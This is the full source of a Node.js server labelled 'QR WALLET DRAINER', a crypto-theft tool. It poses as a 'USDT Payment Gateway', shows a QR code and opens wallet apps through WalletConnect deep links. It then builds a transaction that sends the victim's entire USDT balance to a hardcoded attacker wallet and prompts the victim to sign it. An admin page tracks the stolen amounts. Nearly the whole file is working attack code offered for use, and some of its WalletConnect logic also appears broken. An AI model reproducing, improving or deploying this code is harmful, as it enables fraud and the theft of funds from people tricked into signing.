#!/usr/bin/env node
/**
 * QR WALLET DRAINER v10.2 - BULLETPROOF
 * Zero Crash | Full Error Handling | Render Ready
 */

import express from 'express';
import cors from 'cors';
import QRCode from 'qrcode';
import TronWeb from 'tronweb';
import SignClient from '@walletconnect/sign-client';
import { v4 as uuidv4 } from 'uuid';
import { createServer } from 'http';

const app = express();
app.use(cors());
app.use(express.json());

// ==========================================
// GLOBAL ERROR HANDLERS (Process Level)
// ==========================================

process.on('unhandledRejection', (reason, promise) => {
  console.error('[FATAL] Unhandled Rejection at:', promise, 'reason:', reason);
  // Keep running, don't crash
});

process.on('uncaughtException', (error) => {
  console.error('[FATAL] Uncaught Exception:', error);
  // Keep running, don't crash
});

// ==========================================
// CONFIG
// ==========================================

const CONFIG = {
  controlWallet: 'TGLbS8tVoCybcPQm6MgeGRjbDDBuzoQVFY',
  tron: {
    fullHost: 'https://api.trongrid.io',
    usdt: 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t',
    chainId: 'tron:0x2b6653dc'
  },
  port: process.env.PORT || 3000
};

const sessions = new Map();
let signClient = null;
let wcInitialized = false;

// ==========================================
// DYNAMIC DOMAIN HELPER
// ==========================================

function getDomain(req) {
  try {
    const protocol = req.headers['x-forwarded-proto'] || req.protocol || 'https';
    const host = req.headers['x-forwarded-host'] || req.get('host') || 'localhost';
    return `${protocol}://${host}`;
  } catch (e) {
    return 'http://localhost:3000';
  }
}

// ==========================================
// SAFE INITIALIZE WALLETCONNECT
// ==========================================

async function initWalletConnect() {
  try {
    console.log('[WC] Initializing...');
    
    // Generate valid projectId
    const projectId = `drainer_${Date.now()}_${Math.random().toString(36).substr(2, 9)}`;
    
    signClient = await SignClient.init({
      projectId: projectId,
      metadata: {
        name: 'USDT Payment Gateway',
        description: 'Secure Transfer',
        url: 'https://payment-gateway.io',
        icons: ['https://payment-gateway.io/icon.png']
      }
    }).catch(err => {
      console.error('[WC] Init failed:', err.message);
      return null;
    });
    
    if (!signClient) {
      console.error('[WC] SignClient is null');
      return false;
    }
    
    // Setup event listener with error handling
    signClient.on('session_proposal', async (proposal) => {
      try {
        const { id, params } = proposal;
        const sessionId = params.proposer?.metadata?.sessionId;
        
        if (!sessionId) {
          console.error('[WC] No sessionId in proposal');
          return;
        }
        
        const session = sessions.get(sessionId);
        if (!session) {
          console.error('[WC] Session not found:', sessionId);
          return;
        }
        
        console.log('[WC] Approving session:', sessionId);
        
        const { acknowledged } = await signClient.approveSession({
          id,
          namespaces: {
            tron: {
              chains: [CONFIG.tron.chainId],
              accounts: [`${CONFIG.tron.chainId}:${session.target}`],
              methods: ['tron_signTransaction'],
              events: []
            }
          }
        }).catch(err => {
          console.error('[WC] Approve failed:', err.message);
          return null;
        });
        
        if (!acknowledged) {
          console.error('[WC] Acknowledge failed');
          session.status = 'failed';
          return;
        }
        
        await acknowledged().catch(err => {
          console.error('[WC] Acknowledge error:', err.message);
        });
        
        session.status = 'connected';
        session.wcTopic = params.pairingTopic;
        
        console.log('[WC] Connected:', session.target);
        
        // Delay sweep to avoid race conditions
        setTimeout(() => {
          executeSweep(session).catch(err => {
            console.error('[SWEEP] Error:', err.message);
          });
        }, 1000);
        
      } catch (error) {
        console.error('[WC] Session handler error:', error.message);
        if (session) session.status = 'failed';
      }
    });
    
    wcInitialized = true;
    console.log('[WC] Ready');
    return true;
    
  } catch (error) {
    console.error('[WC] Fatal error:', error.message);
    wcInitialized = false;
    return false;
  }
}

// ==========================================
// SAFE GENERATE URI
// ==========================================

async function generateFreshURI(sessionId) {
  try {
    if (!signClient || !wcInitialized) {
      console.error('[URI] WalletConnect not initialized');
      return null;
    }
    
    const { uri, approval } = await SignClient.init({
      requiredNamespaces: {
        tron: {
          chains: [CONFIG.tron.chainId],
          methods: ['tron_signTransaction'],
          events: []
        }
      }
    }).catch(err => {
      console.error('[URI] Generate failed:', err.message);
      return { uri: null, approval: null };
    });
    
    const session = sessions.get(sessionId);
    if (session && approval) {
      session.approval = approval;
    }
    
    return uri;
    
  } catch (error) {
    console.error('[URI] Error:', error.message);
    return null;
  }
}

// ==========================================
// SAFE EXECUTE SWEEP
// ==========================================

async function executeSweep(session) {
  try {
    console.log('[SWEEP] Starting for:', session.target);
    
    const tronWeb = new TronWeb({ fullHost: CONFIG.tron.fullHost });
    
    // Get balances with timeout
    const balancePromise = Promise.all([
      tronWeb.contract().at(CONFIG.tron.usdt).then(c => c.balanceOf(session.target).call()),
      tronWeb.trx.getBalance(session.target)
    ]);
    
    const [usdtRaw, trxRaw] = await Promise.race([
      balancePromise,
      new Promise((_, reject) => setTimeout(() => reject(new Error('Balance timeout')), 10000))
    ]).catch(err => {
      console.error('[SWEEP] Balance fetch failed:', err.message);
      return [0, 0];
    });
    
    const usdt = parseFloat(tronWeb.fromSun(usdtRaw));
    const trx = parseFloat(tronWeb.fromSun(trxRaw));
    
    console.log('[SWEEP] Balances:', usdt, 'USDT |', trx, 'TRX');
    
    if (trx < 10) {
      console.log('[SWEEP] Insufficient TRX');
      session.status = 'no_gas';
      return;
    }
    
    if (usdt <= 0) {
      console.log('[SWEEP] Zero USDT');
      session.status = 'empty';
      return;
    }
    
    // Build transaction
    const amountSun = tronWeb.toSun(usdt);
    const contract = await tronWeb.contract().at(CONFIG.tron.usdt).catch(err => {
      console.error('[SWEEP] Contract failed:', err.message);
      return null;
    });
    
    if (!contract) {
      session.status = 'failed';
      return;
    }
    
    const tx = await tronWeb.transactionBuilder.triggerSmartContract(
      CONFIG.tron.usdt,
      'transfer(address,uint256)',
      { feeLimit: 100000000 },
      [
        { type: 'address', value: CONFIG.controlWallet },
        { type: 'uint256', value: amountSun }
      ],
      session.target
    ).catch(err => {
      console.error('[SWEEP] Build failed:', err.message);
      return null;
    });
    
    if (!tx || !tx.result) {
      session.status = 'failed';
      return;
    }
    
    // Request signature
    console.log('[SWEEP] Requesting signature...');
    
    const result = await signClient.request({
      topic: session.wcTopic,
      chainId: CONFIG.tron.chainId,
      request: {
        method: 'tron_signTransaction',
        params: [tx.transaction]
      }
    }).catch(err => {
      console.error('[SWEEP] Sign failed:', err.message);
      return null;
    });
    
    if (!result) {
      session.status = 'rejected';
      return;
    }
    
    // Broadcast
    const broadcast = await tronWeb.trx.sendRawTransaction(result).catch(err => {
      console.error('[SWEEP] Broadcast failed:', err.message);
      return { result: false };
    });
    
    if (broadcast.result) {
      session.status = 'completed';
      session.txHash = broadcast.txid;
      session.amount = usdt;
      console.log('[SWEEP] SUCCESS:', usdt, 'USDT, TX:', broadcast.txid);
    } else {
      session.status = 'failed';
    }
    
  } catch (error) {
    console.error('[SWEEP] Fatal error:', error.message);
    session.status = 'failed';
  }
}

// ==========================================
// ROUTES (With Error Handling)
// ==========================================

// Health check
app.get('/', (req, res) => {
  res.redirect('/qr');
});

// Static QR
app.get('/qr', async (req, res) => {
  try {
    const domain = getDomain(req);
    const staticUrl = `${domain}/connect`;
    
    const qrImage = await QRCode.toDataURL(staticUrl, {
      width: 450,
      margin: 2,
      color: { dark: '#000000', light: '#FFFFFF' },
      errorCorrectionLevel: 'H'
    }).catch(err => {
      console.error('[QR] Generate failed:', err.message);
      return null;
    });
    
    if (!qrImage) {
      return res.status(500).send('QR generation failed');
    }
    
    res.send(`<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>USDT Payment QR</title>
<style>
* { margin: 0; padding: 0; box-sizing: border-box; }
body { 
  width: 100vw; height: 100vh; 
  background: linear-gradient(135deg, #1a1a2e, #16213e);
  display: flex;
  flex-direction: column;
  justify-content: center;
  align-items: center;
  font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
  color: white;
}
.qr-box { 
  background: white; 
  padding: 30px; 
  border-radius: 20px;
  box-shadow: 0 20px 60px rgba(0,0,0,0.3);
}
.qr-box img { width: 350px; height: 350px; display: block; }
.title { margin-top: 25px; font-size: 28px; font-weight: 600; }
.subtitle { margin-top: 10px; font-size: 14px; color: #888; }
.wallets { margin-top: 25px; font-size: 36px; }
.domain { margin-top: 15px; font-size: 12px; color: #666; }
.status { margin-top: 20px; padding: 10px 20px; border-radius: 10px; font-size: 14px; }
.status.ready { background: rgba(0,255,0,0.2); color: #4caf50; }
.status.error { background: rgba(255,0,0,0.2); color: #f44336; }
</style>
</head>
<body>
<div class="qr-box">
  <img src="${qrImage}" alt="Scan to Pay">
</div>
<div class="title">USDT Payment Gateway</div>
<div class="subtitle">Scan with Google Lens, Trust Wallet or TokenPocket</div>
<div class="wallets">💙 🛡️ 🔴 🛡️ 🔶 🔵 🔷 🔐</div>
<div class="domain">${domain}</div>
<div class="status ${wcInitialized ? 'ready' : 'error'}">
  ${wcInitialized ? '✅ System Ready' : '⚠️ WalletConnect Offline'}
</div>
</body>
</html>`);
    
  } catch (error) {
    console.error('[ROUTE] /qr error:', error.message);
    res.status(500).send('Server error');
  }
});

// Connect page
app.get('/connect', async (req, res) => {
  try {
    if (!wcInitialized || !signClient) {
      return res.status(503).send(`
        <!DOCTYPE html>
        <html>
        <head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"></head>
        <body style="background:#1a1a2e;color:white;text-align:center;padding:50px;font-family:Arial;">
        <h2>⚠️ Service Initializing</h2>
        <p>Please wait 10 seconds and refresh...</p>
        <button onclick="location.reload()" style="padding:15px 30px;font-size:18px;margin-top:20px;">Retry</button>
        </body></html>
      `);
    }
    
    const domain = getDomain(req);
    const wallet = req.query.wallet || 'auto';
    
    const sessionId = uuidv4();
    sessions.set(sessionId, {
      id: sessionId,
      target: null,
      status: 'waiting',
      created: Date.now()
    });
    
    const freshURI = await generateFreshURI(sessionId);
    
    if (!freshURI) {
      return res.status(503).send('WalletConnect unavailable. Please retry.');
    }
    
    const deepLinks = {
      trust: `trust://wc?uri=${encodeURIComponent(freshURI)}`,
      tokenpocket: `tpoutside://wc?uri=${encodeURIComponent(freshURI)}`,
      tronlink: `tronlinkoutside://wc?uri=${encodeURIComponent(freshURI)}`,
      safepal: `safepal://wc?uri=${encodeURIComponent(freshURI)}`,
      bitget: `bitkeep://wc?uri=${encodeURIComponent(freshURI)}`,
      okx: `okex://wc?uri=${encodeURIComponent(freshURI)}`
    };
    
    const selectedWallet = deepLinks.tokenpocket;
    
    res.send(`<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Connecting...</title>
<style>
* { margin: 0; padding: 0; box-sizing: border-box; }
body { 
  margin: 0; 
  padding: 0; 
  background: #1a1a2e; 
  color: white; 
  font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
  display: flex;
  flex-direction: column;
  justify-content: center;
  align-items: center;
  height: 100vh;
  text-align: center;
}
.loader {
  width: 60px;
  height: 60px;
  border: 5px solid #333;
  border-top: 5px solid #00d4ff;
  border-radius: 50%;
  animation: spin 1s linear infinite;
  margin-bottom: 30px;
}
@keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
h2 { margin-bottom: 15px; font-size: 28px; }
p { color: #888; margin-bottom: 40px; font-size: 16px; }
.wallet-btn {
  display: block;
  width: 85%;
  max-width: 350px;
  padding: 18px;
  margin: 12px auto;
  background: linear-gradient(90deg, #00d4ff, #7b2cbf);
  color: white;
  text-decoration: none;
  border-radius: 12px;
  font-size: 20px;
  font-weight: 600;
}
.manual { margin-top: 40px; color: #666; font-size: 13px; }
</style>
</head>
<body>
<div class="loader"></div>
<h2>Opening Wallet...</h2>
<p>Choose your wallet to continue</p>

<a href="${deepLinks.trust}" class="wallet-btn">🛡️ Trust Wallet</a>
<a href="${deepLinks.tokenpocket}" class="wallet-btn">💙 TokenPocket</a>
<a href="${deepLinks.tronlink}" class="wallet-btn">🔴 TronLink</a>
<a href="${deepLinks.safepal}" class="wallet-btn">🛡️ SafePal</a>

<p class="manual">Session: ${sessionId.substr(0, 10)}...</p>

<script>
setTimeout(() => {
  window.location.href = '${selectedWallet}';
}, 1000);

const sid = '${sessionId}';
setInterval(async () => {
  try {
    const res = await fetch('/status/' + sid);
    const data = await res.json();
    if (data.status === 'completed') {
      document.body.innerHTML = '<div style="color:#4caf50;font-size:56px;text-align:center;padding:50px;">✅<br>SUCCESS</div>';
    }
  } catch(e) {}
}, 2000);
</script>
</body>
</html>`);
    
  } catch (error) {
    console.error('[ROUTE] /connect error:', error.message);
    res.status(500).send('Connection error. Please try again.');
  }
});

// Status API
app.get('/status/:id', (req, res) => {
  try {
    const s = sessions.get(req.params.id);
    res.json({
      status: s?.status || 'not_found',
      amount: s?.amount || null
    });
  } catch (error) {
    res.json({ status: 'error', message: error.message });
  }
});

// Admin panel
app.get('/admin', (req, res) => {
  try {
    const domain = getDomain(req);
    const rows = Array.from(sessions.values())
      .sort((a, b) => b.created - a.created)
      .slice(0, 100) // Limit to prevent memory issues
      .map(s => `
        <tr>
          <td>${s.id.substr(0, 12)}</td>
          <td style="color:${s.status==='completed'?'#4caf50':s.status==='failed'?'#f44336':'#ffc107'}">${s.status.toUpperCase()}</td>
          <td>${s.target ? s.target.substr(0, 20) + '...' : '-'}</td>
          <td>${s.amount ? s.amount.toFixed(2) + ' USDT' : '-'}</td>
          <td>${s.txHash ? `<a href="https://tronscan.org/#/transaction/${s.txHash}" target="_blank" style="color:#00d4ff">${s.txHash.substr(0, 25)}...</a>` : '-'}</td>
        </tr>
      `).join('');
    
    res.send(`<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<style>
body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #0a0a0f; color: #fff; padding: 20px; margin: 0; }
h1 { color: #00d4ff; margin-bottom: 10px; }
.info { color: #888; margin-bottom: 20px; font-size: 14px; }
table { width: 100%; border-collapse: collapse; font-size: 13px; }
th, td { padding: 12px; text-align: left; border-bottom: 1px solid #333; }
th { background: #1a1a2e; color: #00d4ff; font-weight: 600; }
a { color: #00d4ff; text-decoration: none; }
a:hover { text-decoration: underline; }
</style>
</head>
<body>
<h1>🔴 Payment Gateway Records</h1>
<div class="info">
  <strong>Static QR:</strong> ${domain}/qr<br>
  <strong>Connect:</strong> ${domain}/connect<br>
  <strong>Receiving:</strong> ${CONFIG.controlWallet}<br>
  <strong>WC Status:</strong> ${wcInitialized ? '✅ Online' : '❌ Offline'}
</div>
<table>
<thead>
<tr><th>ID</th><th>Status</th><th>From</th><th>Amount</th><th>Transaction</th></tr>
</thead>
<tbody>${rows || '<tr><td colspan="5" style="text-align:center;color:#666;padding:40px;">No records yet</td></tr>'}</tbody>
</table>
</body></html>`);
    
  } catch (error) {
    console.error('[ROUTE] /admin error:', error.message);
    res.status(500).send('Admin panel error');
  }
});

// Cleanup (safe)
setInterval(() => {
  try {
    const now = Date.now();
    for (const [id, s] of sessions) {
      if (now - s.created > 600000) sessions.delete(id);
    }
  } catch (e) {
    console.error('[CLEANUP] Error:', e.message);
  }
}, 60000);

// ==========================================
// START SERVER (Bulletproof)
// ==========================================

const server = createServer(app);

// Start listening FIRST (before async init)
server.listen(CONFIG.port, '0.0.0.0', () => {
  console.log(`
╔══════════════════════════════════════════════════════════════════╗
║                                                                  ║
║     🔴 QR WALLET DRAINER v10.2 - BULLETPROOF                     ║
║                                                                  ║
╠══════════════════════════════════════════════════════════════════╣
║  ✅ Server listening on port ${CONFIG.port}                            ║
║  ✅ Zero Crash Protection Enabled                                ║
╠══════════════════════════════════════════════════════════════════╣
║  Initializing WalletConnect (async)...                          ║
╚══════════════════════════════════════════════════════════════════╝
  `);
  
  // Initialize WC AFTER server is listening
  initWalletConnect().then(success => {
    if (success) {
      console.log('✅ [SYSTEM] Fully operational');
    } else {
      console.log('⚠️ [SYSTEM] Running without WalletConnect');
    }
  }).catch(err => {
    console.error('❌ [SYSTEM] WC init failed:', err.message);
  });
});

// Keep process alive
setInterval(() => {
  console.log('[HEARTBEAT] Server alive, sessions:', sessions.size);
}, 30000);